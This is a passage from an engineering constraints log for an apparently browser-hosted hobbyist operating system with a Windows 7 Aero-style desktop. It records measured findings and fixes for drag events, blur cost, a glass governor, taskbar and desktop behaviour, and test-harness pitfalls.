    produced it. A consequence: **a text window cannot be a drag SOURCE**, because only a surface
    delivers pointer events to a process. It can be a TARGET, because the page hit-tests any frame.
    A terminal reaches the clipboard instead, which is what `xclip` is for.

## M10's critic — six findings, six fixes

249. **A `WEV_DRAG_LEAVE` is a retraction, and a modal does not suppress it.** `dragAt` resolved
    the window it was LEAVING through the same filter that decides whether a window may be a
    TARGET — so a window that was entered and then became BLOCKED mid-drag never got its leave. Its
    hover frame stayed on screen for the rest of its life and its own enter/leave counts never
    balanced again. It is M9's own rule read correctly: an ENTER offers something and is input, so a
    modal refuses it; a LEAVE retracts something already delivered. **And there was a second
    instance, found by reading the first**: a session that ended WITHOUT delivering a drop left the
    target believing the pointer was still over it. `--only leave-through-targetof` and
    `--only no-leave-on-end` are the two mutations.
250. **A data file in a provider mount is not executable, and every row was 0o555.**
    `src/kernel/providerfs.mjs` served one mode for every object, and its own comment claimed this
    "makes `SYS_spawn`'s execute check pass here and fail on a data file". Until M10 every row WAS
    a program; the first three data files falsified it. `spawn /usr/share/logo.png` fetched 146
    bytes of PNG for the kernel to evaluate as a module. The manifest carries a per-row mode now —
    `0o555` for a program, `DATA_MODE` 0o444 for data — so the shell answers **EACCES** at the
    prompt, which is where `bench/m10-data/shell.py --clip` asserts it.
251. **A data-object fd is not pollable, and `pollOne`'s fallback said it was always ready.** The
    kind's `read` and `write` are -EINVAL by design, and `poll` reported `POLLIN | POLLOUT` through
    the arm meant for a regular file — so a program holding a clipboard fd and its window fd in one
    set was told the clipboard was readable and refused on every read: a poll-then-read loop spins
    instead of parking. **POLLNVAL** and not 0, because 0 would park on an fd nothing will ever
    make ready.
252. **A refused write leaves no partial payload.** `src/abi.mjs` promises that an object nothing
    can carry is a refusal and not a short count, and the libos's chunking loop was the one place
    that promise could be broken: sixteen 64 KiB chunks accepted and the seventeenth refused -EFBIG
    left a TRUNCATED bitmap readable under a format a receiver trusts. The loop replaces the format
    with zero bytes before returning the errno, because "present and empty" is a state
    `dataobj_get` already distinguishes from absent. Latent when it was found.
253. **A refusal is a result and must be reported as one.** Two paths in `src/bin/img.mjs`
    refused correctly and returned before appending their row, so a bitmap offered but never
    written, or one whose header lied about its size, produced NO row at all — and the page and the
    check both read `shown[0]`, so the failure arrived either as a missing row or as the PREVIOUS
    paste's row. Every path falls through to one `push` now.
254. **A check must not grep a label that is printed unconditionally.** "a program reads the
    clipboard out of /proc/dataobj" matched the literal `clipboard:` — which `/proc/dataobj` prints
    even for an EMPTY slot, as `clipboard:\t-`. So the clause passed against a kernel holding
    nothing, which is precisely the world `--negative text-only` produces, and it sat in that
    control's HELD list. It greps the OFFER now (`paths,bitmap`).

## What M11 measured

Every figure in 255–259 was produced by `bench/m11-glass/probe.py` on **Chrome 157.0.8103.79**,
macOS Darwin 25.6.0, Apple M2 Pro, dpr 2, in both headless (`--disable-gpu`, SwiftShader) and headed
modes — stated because the two engines are different measurements and both were taken.

255. **Frame-only glass is only frame-only as four separately filtered strips.** `backdrop-filter`
    filters the element's border box, so one glass node with an opaque client child painted over
    its middle hides the blur and saves none of it. Measured at 640×440: four strips filter
    **27,260 CSS px²** across 4 glass nodes, against **281,600** for the same window as one node —
    **10.33×**, and 531 windows to gap-04's ~58 M device-px wall against 51. The box figure
    reproduces gap-04's own measured "~51 windows of 640×440" exactly, which is what makes the ring
    figure trustworthy: one accounting over two geometries. So `docs/DECISIONS.md` D13's "~11×
    cheaper" is true of the ring and FALSE of the box, and constraint 49's requirement that a
    governor account the border box is satisfiable only in the ring geometry. The area has ONE
    definition, `ringArea` in `src/wm/aero.mjs`. The bill is four offscreen buffers and four filter
    passes per window, and **that is unmeasured at scale** — gap-04 found area to be the predictor
    and layer count free up to 60 layers, where four strips at 52 windows is 208.
    `designs/REVIEW-FINDINGS.md` §3.
256. **A monotonic gradient does not distinguish a blur from a step, so it must not be the
    assertion.** `PLAN.md` §5 specifies M11's proof as a monotonic gradient across a backdrop seam.
    Measured, A hard step is monotonic: the bare seam, a `blur(0px)` control, a
    `backdrop-filter: none` control and a severed blur chain all report a monotonic rise, so the
    assertion is satisfied by every one of its own negative controls. The figure that separates them
    is **concentration**: the share of the whole transition falling between one adjacent pair of
    samples. Measured: glass 0.078 headless and 0.077 headed, `blur(0px)` 0.963, `none` 0.982,
    severed 0.982, bare seam 1.000. `transition` in `scripts/png.py` is its one definition.
257. **`backdrop-filter: none` is the wrong negative control for glass; `blur(0px)` is the right
    one.** Removing the property also removes the isolated group the `plus-lighter` layers blend
    into, so it moves the sampled pixel for a reason unrelated to blurring — (31,46,71) measured in
    `designs/REVIEW-FINDINGS.md` §8 — and it cannot keep the active/inactive brightness remap,
    because the remap IS a term in the filter. `blur(0px)` cuts only the standard deviation:
    measured, it moves ONE expectation where `none` moves seven. Both are registered, because the
    comparison is the finding.
258. **Aero's afterglow term is not expressible in CSS and is approximated as a flat constant.** The
    term is `luminance709(blurredRGB) * afterglowRGB`, which depends on the blurred backdrop's own
    luminance; `backdrop-filter` yields one filtered copy and a `plus-lighter` sibling layer sees a
    colour, never the pixels beneath it. A second backdrop-filtered node would give a desaturated
    copy, but its backdrop would be the FIRST node's output rather than the desktop, so the layering
    is wrong and the cost doubles. The afterglow and colorization terms are summed into one additive
    layer — exact under that approximation, since Windows 7 uses the same Sky colour for both. What
    is lost: glass over a bright backdrop should afterglow more than glass over a dark one, and does
    not. `ADDITIVE_ALPHA` in `src/wm/aero.mjs` carries the derivation.
259. **A viewport-anchored highlight varies across a sample band on its own, and can satisfy a blur
    assertion by itself.** Aero's specular streak is monitor-anchored, so it is a
    `background-attachment: fixed` gradient with a horizontal gradient of its own across any band
    sampled through it. Found by `scripts/check.py --negative flat-desk`: over a FLAT desktop, where
    there is nothing to blur, the spread assertion still HELD. A glass pixel check therefore needs a
    SPAN assertion as well as a spread one, and the span is what couples it to the seam.
    `--prove-failure` cannot find this: an assertion over a constant still inverts and still fires.
    This is constraint 50's trap reappearing inside the check written to satisfy constraint 50.
260. **An author `display` declaration defeats the `hidden` attribute, and a skin is where that
    bites.** `[hidden] { display: none }` lives in the UA stylesheet, so any author rule setting
    `display` on the same element wins. M11's `.title-box { display: grid }` therefore offered M7's
    End Process affordance on every healthy window from the moment the skin existed. **M7's own
    check could not see it**: `src/wm/window.mjs` sets the attribute correctly and M7 asserts on
    exactly that, and M7's page is unskinned. A visibility assertion MUST read the COMPUTED style,
    never the attribute, and a skin MUST restate `[hidden] { display: none }` for any element it
    gives a `display` to. Found by looking at a screenshot: `bench/m11-glass/shell.py`.
261. **A contrast ratio must linearize before it divides, or it is not WCAG's and is generous.**
    Feeding gamma-encoded luma into `(L1 + 0.05)/(L2 + 0.05)` overstates contrast by enough to
    cross the threshold: a glyph/halo pair at luma (128, 0) reads 11.0:1 unlinearized and 5.3:1
    correctly, and (255, 128) reads 2.6:1 against 1.8:1 — both straddle AA's 4.5.
    `_relative_luminance` in `scripts/png.py` applies the sRGB transfer function, and names the
    weight-then-linearize approximation it still makes. Correcting it sharpened a control:
    `--negative no-halo` moves only the BRIGHT side of the seam, because white glyphs over the dark
    half have adequate contrast unaided (6.0:1) and over the bright half have none (1.3:1).
262. **A signed `max` over a difference series is a hole in whatever gate reads it.** M11's
    `concentration` is `largest jump / span`, and taking `max(jumps)` rather than
    `max(abs(jumps))` returns a negative number for any band whose luminance falls left to right —
    which then satisfies `concentration <= threshold` unconditionally. Half of all possible sample
    runs passed the gate by construction.
263. **A click on a disabled control dispatches nothing, so an assertion after one cannot fail.**
    `HTMLElement.click()` returns early for a disabled form control, so "the box did not move after
    clicking minimize" was true however the buttons behaved. A caption button's inertness MUST be
    driven as REAL input — a press, movement and a release — because that is the gesture that can
    move a window and the one that tests whether the press falls through to the caption underneath.
    Shown capable of failing with `pointer-events: none` on `.title-box`: the drag moved the window
    by exactly its own vector.

## What M12 measured

264–268 were produced by `bench/m12-governor/probe.py` and `probe.mjs`; the sweep's rows are in
`bench/m12-governor/results-swiftshader.json`, named by engine so a software-rasteriser frame time
cannot be quoted as an Aero one. **The frame-rate figures are SwiftShader at 60 Hz, not Aero**, and
are quoted only as ratios at equal area — see 266.

264. **Constraint 49's own kill gate cannot fire against the geometry that shipped, and this is the
    second time that gate has been mis-sized.** 49 and `PLAN.md` §5 both size it at "52 glass
    terminals at 640×440 (53.7 M device px)", which is BOX accounting. Under M11's four-strip ring
    (constraint 255) a 640×440 window filters 109,040 device px at dpr 2, so 52 of them are
    **5.7 M, 10% of the 45 M budget**, and reaching it needs **413 windows** against `WIN_CAP` 32
    per process. The first mis-sizing was the 4× dpr error recorded in `docs/DECISIONS.md`
    §Corrections; this one has the same cause — **a gate sized from an arithmetic rather than from
    a run.** A kill gate MUST be derived from the geometry that ships, and a milestone whose gate is
    unreachable MUST assert that fact instead of pretending to test it.
265. **The blur budget does not bind on any reachable desktop under ring glass, and that is a
    consequence of the geometry rather than of the threshold.** A ten-window desktop is 1.09 M
    device px, 2% of `BLUR_OFF_AT`. The governor is still built, armed and exercised — the same
    shape as `SURFACE_BUDGET_PX` — but its degrade branch is reachable only through a lowered
    budget, so the bench-boot hook is load-bearing for the proof rather than a convenience.
266. **Filter passes are free to ~208 and cost beyond ~800, at fixed area.** gap-04 concluded "the
    predictor is area, not layer count: 60 windows at 35 M is free" while varying both together,
    and M11's four-strip ring pays four filtered boxes per window where gap-04's paid one. Holding
    the filtered area fixed at 5.7 M device px and changing only the number of boxes: 52 → 29.3 fps,
    104 → 30.0, 208 → 28.0, 832 → 13.8, 1664 → 8.4. So the ring's 4× pass multiplier costs nothing
    at any window count the caps allow. **Nothing accounts passes**, which is recorded rather than
    guarded because 200 windows would be needed to reach the knee.
267. **No frame-rate figure is obtainable in this environment, so M12's fps gate is recorded as
    unmeasurable rather than answered.** `scripts/check.py` runs `--headless=new` with
    `--disable-gpu` and SwiftShader, pinned at **60.0 fps** — against the 120 Hz gap-04 measured,
    and constraint 36 notes a 60 Hz panel has twice the per-frame budget. A headed window driven
    through CDP is throttled to **8.9 fps**, because Chrome will not paint a window it believes
    occluded, and `Page.bringToFront` hangs on a window nothing can focus. A harness that cannot
    reach its subject MUST say so: `bench/m12-governor/probe.py` labels every row with its engine
    and its verdict refuses to conclude unless it ran headed. The validation that it measures the
    right thing is that its 20 ms main-thread stall control reads 49.2 fps against gap-04's 49.3.
268. **A window's backdrop is the window beneath it, so a glass pixel check must stage its
    windows.** A caption over another window's opaque client area filters white plastic, not the
    desktop. Measured: both of M12's sampled bands came back uniform at span 0.86 luma, and the
    proof failed for a reason that had nothing to do with its subject. A check comparing a glass
    caption against a flat one MUST place both over bare desktop — stacked rather than cascaded,
    straddling one seam — and MUST assert that placement. The reference band has the same hazard in
    reverse: "near the bottom of the desktop" sampled the Aero background below the seam element
    and read span 0.0, so the band is located by `elementFromPoint` and not by arithmetic.
269. **Hysteresis is only needed where the action changes the measured input, and a governor
    should be built so it does not.** M12's first governor summed the ring area of the windows that
    still had glass, so flattening one lowered the input, which re-admitted it, which raised the
    input again. Summing the **all-glass** cost instead makes the input independent of the action:
    the keep-set is a pure function of (stack, costs, budget) and the governor settles in one pass.
    The loop was the defect, not the absence of damping. **Two consequences that are easy to get
    wrong in the other order:** a restore edge below the budget creates a stuck state, because a
    single window whose own cost exceeds that edge can never be re-admitted (`0 + c > 0.8c` for
    every c) — measured twice; and a `no-hysteresis` negative control against the corrected
    accounting **breaks nothing**, so it was replaced by `--negative stale-costs`.
270. **An admission controller must re-run on a restack, not only on an area change.** M12's
    governor ran on create, on the page's geometry report and on destroy — every event that changes
    the AREA — and not on a raise, which changes only the ORDER. So a window the user clicked to the
    front stayed flat while a window now beneath it kept its glass: the outcome `--negative
    top-first` exists to detect, reachable in the shipped path with no control enabled. The fix is
    structural: the keep-set is recomputed from the top of the stack on every run, so the flat set
    follows the order by construction. A governor that walks its own previous flags cannot express
    a swap.
271. **A window's show state is the kernel's and its geometry is the page's, and the restore box
    goes with the state.** M14 added `WIN_SET_STATE` (`WST_NORMAL | MIN | MAX | SNAP_L | SNAP_R`),
    and the division is `WIN_SET_BOX`'s: a maximized window fills the work area, a fact only the
    page has, so the page lays the frame out and reports the box through `win-geom`, while the
    kernel records WHICH state, WHO is the desktop, and WHERE a docked window came from. The kernel
    owns the state for three reasons that are not aesthetic: minimizing changes the blurred area
    and constraint 49's admission controller is over that area; a desktop window's place at the
    bottom of the stack is the z-order (226); and "there is one desktop" is a uniqueness two
    processes that cannot see each other have no way to agree on. **The restore box is the kernel's
    for a measured reason**: the page may be re-laid-out at any moment (`WinHost.relayout`), so a
    restore point living only in the page comes back wrong after one. And restoring a MINIMIZED
    window must give back what it WAS — Win32's `SW_RESTORE` — so `setState` answers the state it
    Settled on rather than the one it was asked for.
272. **A maximized window fills the work area, not the screen, and reserving the strip must
    re-clamp what is already there.** A window covering the taskbar is a window a user cannot get
    out from under: there is no keyboard route to the Start orb. `WinHost.reserve` therefore calls
    M13's `relayout`, because a maximized window laid out before the shell appeared is laid out
    against a desktop that no longer exists. `--negative no-workarea` is the world where it does
    not.
273. **A snap threshold is a pair, and the two gestures release on different measurements.** Snap
    ARMS at 1 px of pointer-to-edge and a snapped window RELEASES after 20 px of drag-out; a
    MAXIMIZED window releases after 50 px of HORIZONTAL movement alone. With one threshold a window
    snapped at the edge un-snaps on the next motion sample and flickers for as long as the button
    is held — and the second measurement is not a stricter version of the first: a maximized
    window's caption is at the top of the work area, so a user reaching for it drags downward
    constantly and a total-distance rule would un-maximize on every brush. Both edges of both
    thresholds are driven with a real pointer (`www/m14.html` proof 1), and
    `--negative no-snap-hysteresis` collapses the release onto the arm.
274. **A window with no frame on screen filters nothing, so the blur governor must charge it
    zero.** A MINIMIZED window is not rendered and the DESKTOP has no caption or ring by definition.
    Charging either is constraint 49's under-read from the other side, and it would make a desktop
    full of minimized windows take the glass off the one in use. This also closes M12's own open
    item: nothing had ever driven a minimize through the governor, so the claim that constraint 49's
    event list was covered rested on the shape of the ABI rather than on a run. `www/m14.html`
    proof 3 is the run, and it asserts the governor's input dropped by exactly the minimized
    window's ring.
275. **The shell is page-side chrome and its contents are a process's published rows.** The
    taskbar, the start menu, a jump list and the desktop's icons are rendered by the page, and the
    reason is arithmetic: a display list has no text op and no image op (`src/abi.mjs` `DL_*`), and
    a `WEV_POINTER` is only delivered while a button is down — so a process-drawn Superbar could
    have neither labels nor hover, and a rubber band is not expressible as a stream of filled
    rectangles. What keeps that honest is `win_items`: a window publishes rows, each flagged for
    where it appears, and activation returns as `WEV_ITEM` with an INDEX the kernel validates
    against the list it holds. So the desktop's icons are a process reading the filesystem, and
    `--negative no-items` — the kernel accepting a list and discarding it — is the run that tells
    that apart from a page drawing a hard-coded menu. **The second, separately-gated management
    endpoint `docs/research/09-hobbyist-os-actions.md` §4 requires is therefore not needed here**,
    and that is a conclusion rather than a shortcut: a taskbar needs cross-process window
    enumeration no ordinary client may have, and the page already holds every window's frame
    because `win-create` built it. A taskbar as a PROCESS would need the endpoint.
276. **A page-rendered string that came from a program must be set as text, never as markup.** M14
    put program-supplied strings into page chrome in four new places — a taskbar button's label, a
    jump-list row, a start-menu row, a desktop icon's caption. `textContent` is the whole of the
    defence, and the icon beside it is drawn from an integer id precisely so that no program ever
    supplies markup (`src/wm/icons.mjs`). A row's label is bounded at `WITEM_LABEL_MAX` and its
    list at `WIN_ITEM_CAP`, because a shell has to lay it out.
277. **There is one desktop, it lives at the bottom of the stack, and it is not a window a user can
    move.** `WROLE_DESKTOP` is refused with -EBUSY while another live window holds it, and with
    -EINVAL for a window with an owner — the owner chain exists so a dialog rides above its owner,
    and the desktop is the one window nothing may ride above. A raise on it is a no-op rather than a
    refusal: the page posts `win-raise` for every frame a pointer lands on, so without that a click
    on the wallpaper would bury every window on screen. It has no show state, no drag and no
    resize, and its geometry is the work area.
278. **An icon set must be redrawn, and the drawing belongs to the page while the choice belongs to
    the program.** Constraint 37 forbids shipping Microsoft's icons; what crosses the ABI is a
    `WICON_*` ID, chosen by a program from a closed dense table, and the vector drawing for each
    lives in `src/wm/icons.mjs` with a self-test that refuses an id the table declares and the
    drawings do not cover. A program that named a FILE instead would be asking the shell to load an
    image from the filesystem on its behalf. What is reproduced is the GRAMMAR of the Aero style —
    3/4 perspective, a light edge on top, a vertical gloss, a 1 px darker outline, saturated accents
    on a desaturated body.
279. **A driven gesture is not the gesture a hand makes, and the differences must be measured
    rather than assumed.** `bench/m14-shell/input-probe.py` records every DOM event
    `Input.dispatchMouseEvent` really delivers, and three of its rows decided code. **A pointer
    capture retargets the compatibility mouse events**: with a capture taken in `pointerdown`,
    `click` and `dblclick` are dispatched at the CAPTURING element rather than at what is under the
    pointer — so a desktop icon's double-click arrived at the icon VIEW, `closest('.desk-icon')`
    was null, and a gesture that landed squarely on an icon activated nothing while the view's own
    counters read two clicks and zero activations. A handler that needs to know WHAT was hit must
    fall back to a coordinate hit test. **On macOS a Ctrl-click is the secondary click**: it
    delivers `contextmenu` and no `click` at all, so a multi-select gesture driven with `ctrlKey`
    selects nothing and opens a menu — the desktop accepts Meta beside Ctrl. **A right press
    delivers both `pointerdown` with `button === 2` and `contextmenu`**: the jump list's real defect
    was a DRIVER that sent a left button for a gesture named `rightclick`, and the measurement is
    what separated "the browser does not deliver this" from "it was never sent".
280. **A restore point is consumed by the return it pays for, and a side that placed a window
    itself must not be overruled by the answer.** The page applies whatever box a `win-show`
    carries, so a window that was maximized, restored, DRAGGED and then minimized came back to where
    it had been two gestures earlier — and because the page reports the box it settled on, the
    kernel recorded the wrong place too. The box travels with the post that uses it and is cleared
    behind it. The same assignment fired mid-drag, because an undock places the frame under the
    pointer and then asks for NORMAL, so the answering post moved the window out from under the
    hand: the page marks a geometry it placed itself and the next state change leaves it alone.
281. **A window's content mode changes once, and the desktop role is part of that rule rather than
    an exception to it.** `win_surface` already answers -EINVAL to a `write(2)` after a surface
    exists, because two renderers for one window's inside is two places the same pixel can come
    from. Taking `WROLE_DESKTOP` replaces the text widget with an icon view, and nothing can put a
    terminal back — so giving the role up left a window with a desktop's insides, no keyboard and a
    place at the bottom of the stack. The role is one-way, -EINVAL in reverse. **And a forced state
    change must be ANNOUNCED**: the role makes a minimized window normal, and the page writes its
    own copy of the state only from a `win-show`, so without the post the frame stayed hidden while
    the kernel believed otherwise — unrecoverable, because a desktop refuses a state change.
282. **A publisher truncates, and a list published whole must be committed whole.**
    `WITEM_LABEL_MAX` is 64 bytes and `WIN_ITEM_CAP` is 64 rows, and `win_items` refuses a list that
    exceeds either — so one 65-byte filename on the desktop made every icon, every start-menu row
    and every jump-list command disappear at once. The publisher is the side that knows what a row
    is FOR, so it shortens the label and caps the list, and the cut is reported rather than silent.
    **And the publisher's own array must not be replaced until the kernel has accepted the list**:
    `WEV_ITEM` carries an index, so a refused publish that left the two sides holding different
    lists would have a validated index address the wrong row.
283. **The page at the obvious URL must be the product, and a harness must say that it is one.**
    `www/m14.html` ran its proofs by default and put the desktop behind `?live=1`. The proofs stage
    their own fixture windows and then block in `gestureAsker` waiting for a driver, so a person who
    opened the obvious URL got windows nobody asked for, caption buttons belonging to a sequence
    halfway through, and `Error: nothing performed the … gesture` sixty seconds later. Three defects
    were reported off that page and none was a defect. The default is the desktop now and
    `?proofs=1` is the harness's to ask for. **And any page that blocks on a gesture must SAY SO on
    itself**: after 2,500 ms `gestureAsker` paints a banner naming the gesture and the URL that
    gives the product, removed the moment anything drives it.
284. **A dropped desktop icon takes the nearest free cell, and the cell-to-pixel map has one
    definition.** `#cellAt` is the declared inverse of `#boxFor` — the relationship `surface.mjs`
    states between `clientAt` and `pointAt` — which is what makes a drop land exactly where the
    auto-layout would have put it; a second copy of that map is how a dragged icon comes to sit a
    few pixels off its neighbours' column. The arrangement holds a CELL and not a pixel, so a
    resized desktop re-lays it out instead of stranding an icon off the edge. **Snapping makes
    stacking reachable**, because before it a dropped icon sat between cells: so the dragged cells
    are reserved before anything is laid out, and the drop takes the nearest FREE cell. The old
    clause asserted the icon arrived at exactly `+160,+90`, which is a statement about the POINTER
    and true of a view with no grid at all — the delta is 173x61 against an 86x88 cell now.
285. **A panel's width is derived from what is in it, per kind.** `.shell-popup`'s
    `max-width: 320px` is right for a menu row and wrong for a 208 px thumbnail: a group of two
    laid out 422 px of content inside a 218 px panel, and `overflow: visible` painted the second
    thumbnail OUTSIDE the glass. Measured at 1320x900: cell 2 at x=434 in a panel spanning
    220..438, and 432 px wide with both inside after. The cap is derived from `THUMB_W` and
    `THUMBS_PER_ROW`. **And a preview at that size must be RECOGNISABLE rather than legible**: nine
    lines of 9 px text on a near-white fill reads as a blank rectangle, so a text window's
    thumbnail is drawn as a miniature window.
286. **An outline carries its own contrast, in two tones.** A near-white 2 px border is crisp over a
    dark desktop and invisible over a light one — the snap ghost and the rubber band over any pale
    wallpaper. Pairing the light ring with a dark one outside it means whichever tone the backdrop
    swallows, the other shows.
287. **An interactive driver opens a window and ends when it is closed, and binds an ephemeral
    port.** `bench/m7-win/drive.py --live` took `cdp.Browser()` at its default, which is HEADLESS,
    so it opened no window and then span for 300 s waiting for a terminal state a live page never
    reaches. It also spawned `scripts/serve.py --port 8711` with both streams sent to DEVNULL, so a
    port already in use arrived as a blank page with no message — and 8711 appeared in no document
    while `scripts/serve.py` alone serves 8000. `bench/m10-data/shell.py` and
    `bench/shell-reports/repro.py` both claimed 8717. Every driver binds `serve.Server` in process
    on port 0 now and prints the URL.
288. **An inline page module needs a parse gate, because the browser harness cannot name one.** A
    `const` that shadowed a binding fifty lines above it in `www/m14.html` took `scripts/check.py
    --only m14` **420 seconds** to report, as BROKEN with `never became true within 420.0s`: the
    page threw before it rendered. `scripts/check_pages.py` extracts every
    `<script type="module">` and runs `node --check` over it in about a second. It parses and does
    not execute.
289. **A window that opens on the desktop's icon column makes the desktop stop working, and it
    looks like nothing else.** `git show 21ccf39:bench/m25-grid/iconview.mjs` fills cells down the
    first column, Windows 7's own order, so the icons occupy roughly x 8..94 from the top down.
    `term` created its window with no x or y at all, which is 0,0, and `files`, `editor` and `paint`
    each asked for x:40. Measured in Firefox with `elementFromPoint`: after opening one thing, **4
    of 4 icons answered `window:Terminal` instead of their own icon**. Twice reported as "I'm
    unable to open anything". **`elementFromPoint` and not a rectangle overlap is what has to be
    asserted**: what decides where a double-click lands is the hit test.
    `WIN_ORIGIN_X`/`WIN_ORIGIN_Y` in `src/libos/std.mjs` is the one definition of a corner clear of
    the column — userland's, because the kernel knows nothing about icons (D39).
290. **A program with no window is not an application, and the start menu lists applications.**
    Most of `/usr/bin` writes to stdout and owns nothing. Spawned bare from a row, those programs
    started a process that wrote to a stdout nobody was showing and exited: 20 of 26 rows appeared
    broken. The first correction inverted the default — a row for a program not in
    `OPENS_OWN_WINDOW` ran it inside a terminal (`term --run <name>`) — on the argument that a menu
    hiding what a reader can run would disagree with the filesystem.
    **That argument is withdrawn, by instruction, 2026-12-16.** It was wrong twice over. It is not
    what Linux does: a menu is built from desktop entries, *"Information about each application
    (menu item) is stored in a desktop entry"*
    (<http://specifications.freedesktop.org/menu/latest/>), and coreutils ships none — which is
    exactly why no Linux menu carries a row for `ls`. And a row reading `cat (in a terminal)` is not
    a program a reader was looking for; it is a prompt they could have opened from the one row that
    is an application. Measured on this tree by `scripts/check.py --only landing`: 30 of the 45
    programs in `/usr/bin` own no window, so the menu was **44 rows to reach 14 applications**.
    So the set is the menu's membership test and not a launch strategy: a program outside
    `OPENS_OWN_WINDOW` gets **no row at all**. **It is still an allowlist and not a denylist**: a
    new program is absent from the menu until someone says it draws its own window
    (`docs/PROCEDURES.md` §5 step 4), and the cost of that default being wrong is a missing row
    rather than a row that silently does nothing. A reader reaches every other program the way
    Linux intends — from a prompt, and `term` is in the menu.
    `term --run <name>` survives and is NOT dead: it is what an installed package's desktop entry
    is launched with, which is the spec's own `Terminal=true`. `--run` writes to the pty master
    after the first output, never an exec: the master is the input side, so the line discipline
    echoes the command and the reader is left at a live prompt.
291. **Two windows on the same corner are one window a reader cannot see.** Programs name their own
    geometry and several name a CONSTANT, so a second `files` landed exactly on the first —
    reported as "a double-click on a folder does nothing". `WinMgr.#cascade` steps a new window
    down-right by `CASCADE_STEP` while its top-left corner matches a live, floating, non-desktop
    window's; the kernel is where this can live because it is the only side that knows every
    window. **The rule is deliberately narrow**: an EXACT corner collision steps, a mere overlap
    does not. A minimized or docked window is not stepped off, because it is not where its box says
    it is, and neither is the desktop, which is at 0,0.
292. **Firefox can be driven with real input, and the claim that it cannot was costing milestones.**
    `bench/m7-win/firefox.py` opens "Mozilla removed CDP, so there is no driver", true of CDP and no
    longer true of Firefox: **156 speaks WebDriver BiDi**, over a WebSocket, with
    `input.performActions` delivering events that carry `isTrusted === true` — verified by
    `scripts/bidi.py`'s own self-test. The endpoint is `--remote-debugging-port`, the path is
    `/session` and not `/`, and the handshake must carry NO `Origin` header or Firefox refuses it.
    The gap it closes is constraint 40's whole class: five milestones shipped defects that a person
    found by hand (175, 206, the dpr-1 blur band, 264, and 289).
    `bench/m14-shell/firefox-drive.py` is the gate, and `--prove-failure` parks a window on the
    icon column to show it can fail.
293. **A display list needs a text op, and a text run is a header plus continuation records.**
    "A display list has no text op" was stated in `CLAUDE.md` for four milestones and used in two
    arguments — why the taskbar is page-side (D39) and why a process cannot draw a desktop. Both
    still hold. What did not hold is the consequence a reader hit: `src/bin/files.mjs` could draw a
    row and not what the row WAS, so the file manager was columns of amber and blue stripes and the
    reply was "the file system view is not correct".
    **A record is 32 bytes and a string is not**, so the three candidates were a string table
    appended to the batch (changes the call's payload shape, which the kernel counts in records), a
    kernel-side intern table (new calls, new state, a lifetime to get wrong), and CONTINUATION
    RECORDS. The last is purely additive: the batch stays a whole number of fixed-size ops and
    `DL_MAX_OPS` already bounds a call at 2,048 records — one header plus 24 bytes of UTF-8 each.
    `encodeTextRun` and `textOfOps` in `src/abi.mjs` are declared inverses and the selfTest asserts
    the round trip, including the two cases the arithmetic gets wrong first: a run that exactly
    fills its last record, and a multi-byte character.
    **A header whose data is missing is refused WHOLE**, by the kernel, before anything is drawn:
    half a filename reads as a filename. It is the only interpretation the kernel does of a display
    list, and it is validation and not rendering — `src/wm/surface.mjs` is still the one renderer,
    using the same codec.
294. **A list view must make its overflow reachable and say where in the list it is.** `/usr/bin`
    is 32 entries, which at a 22 px row is a 736 px surface — a window taller than the work area.
    **This constraint said the opposite until M17, and the premise is what was falsified, not the
    judgement.** It read **"a list view with no wheel event must state its overflow, not grow"**,
    because the window ABI delivered `WPTR_DOWN`, `WPTR_UP` and `WPTR_MOVE` and no wheel, so a
    scrollbar would be a control the program cannot receive input for. The surface was capped at
    `MAX_ROWS` and the remainder SAID "+8 more — run `ls /usr/bin` to see them all". That was
    correct for the ABI as it stood.
    **`WEV_WHEEL` and `DL_CLIP` remove the premise.** `START_ROWS` in `src/bin/files.mjs` and
    `ROWS_WANTED` in `src/bin/top.mjs` now bound the opening height and no longer the list. The
    obligation that replaces it has two halves and the second is not optional — a list that scrolls
    and does not say where it is is a list a reader is lost in — so the header carries
    `<first>-<last> of <total>` right aligned beside the column names, and the clip is what stops
    the scrolled row above the viewport painting over it.
    **The evidence is a driven wheel.** `check_m17`, over `www/m17.html?proofs=1`, dispatches real
    `wheel` events over a 40-entry directory: `the row at the viewport top changed`, `a row
    overhangs the header`, `and the header survived the scroll, as a pixel` (a PIXEL read, because
    an unclipped row paints over the header and the two worlds are the same display list otherwise)
    and `it clamped at both ends`. `--negative no-clip` is the world where the header clause fails
    and the clamp clauses hold. The magnitude clause is asserted against the delta the page
    RECEIVED, for constraint 297's reason.
    **There is still no scrollbar.** A thumb is DRAGGED, and press-then-move inside a `files` row
    already begins a data-object drag (`src/bin/files.mjs:965-973`) whose session belongs to the
    kernel once it starts (constraint 243). A wheel is aimed and carries no session.
    **And a type column must carry information.** The first legible version printed `fmt?0` on
    every row of `/usr/bin`, which is `fmtName(0)` for a file whose extension nothing maps. One
    `lstat` per row buys the execute bit, which is what `ls -l` already costs, and the column reads
    DIR, a format name, PROG, or a dash in that order of specificity. The format is shown where
    there is one because the format decides whether the row can be DRAGGED.
295. **A hover flyout and its button are one hover target, with a gap between them.** The taskbar's
    thumbnail panel sits `TASKBAR_H + 6` px above the bar, so moving the pointer from a button up to
    a thumbnail crosses pixels over NEITHER element — and `pointerleave` on the button closed the
    panel at once. Reported as "unable to scroll up to focus on a specific process": there was
    nothing to scroll, the panel was being taken away mid-gesture. The close is SCHEDULED
    (`HOVER_CLOSE_MS`) and entering either the button or the panel cancels it.
    `bench/m14-shell/firefox-hover.py` does the gesture and `--prove-failure` restores the instant
    close. **And the control had to be armed after the spawn**: `Taskbar.sync` rebuilds the button
    band when a window appears, so listeners attached before it are on elements that no longer
    exist. The first version of that control broke nothing, and the gate said so rather than
    passing.
296. **`/dev/null` takes a write, and it is the only row of a generated mount that may.**
    `cmd > /dev/null` answered EROFS: `/dev` is a `SynthFS` with `mutErrno: "EROFS"`, so every row
    refused a write-open. Found while writing a task-manager gate that needed a deliberately busy
    process — `yes > /dev/null &` failed at the open.
    **It reuses `makeSink`, which is not the mechanism M7 deleted.** That was `/dev/console`: a name
    that opened to a kernel object, with a lifetime and a window behind it (constraint 211). A sink
    has no object, no lifetime and no capability — a counter and an FNV checksum — so the exception
    is "this one name accepts bytes and forgets them". The checksum is why it is not a no-op.
    **Three layers had to agree and the first two attempts missed one each.** `openDecision`
    refuses `wantW`; a shell's `>` also passes `O_CREAT`, which the first fix did not excuse; and
    `calls.mjs` refuses a write to a read-only MOUNT *before* consulting the filesystem, which the
    second fix did not reach. The rule stays at the mount and the exception is the filesystem's to
    declare, through `SynthFS.isSink`.
    **The exception is exactly one row, and that is asserted**: `echo x > /dev/trace` still answers
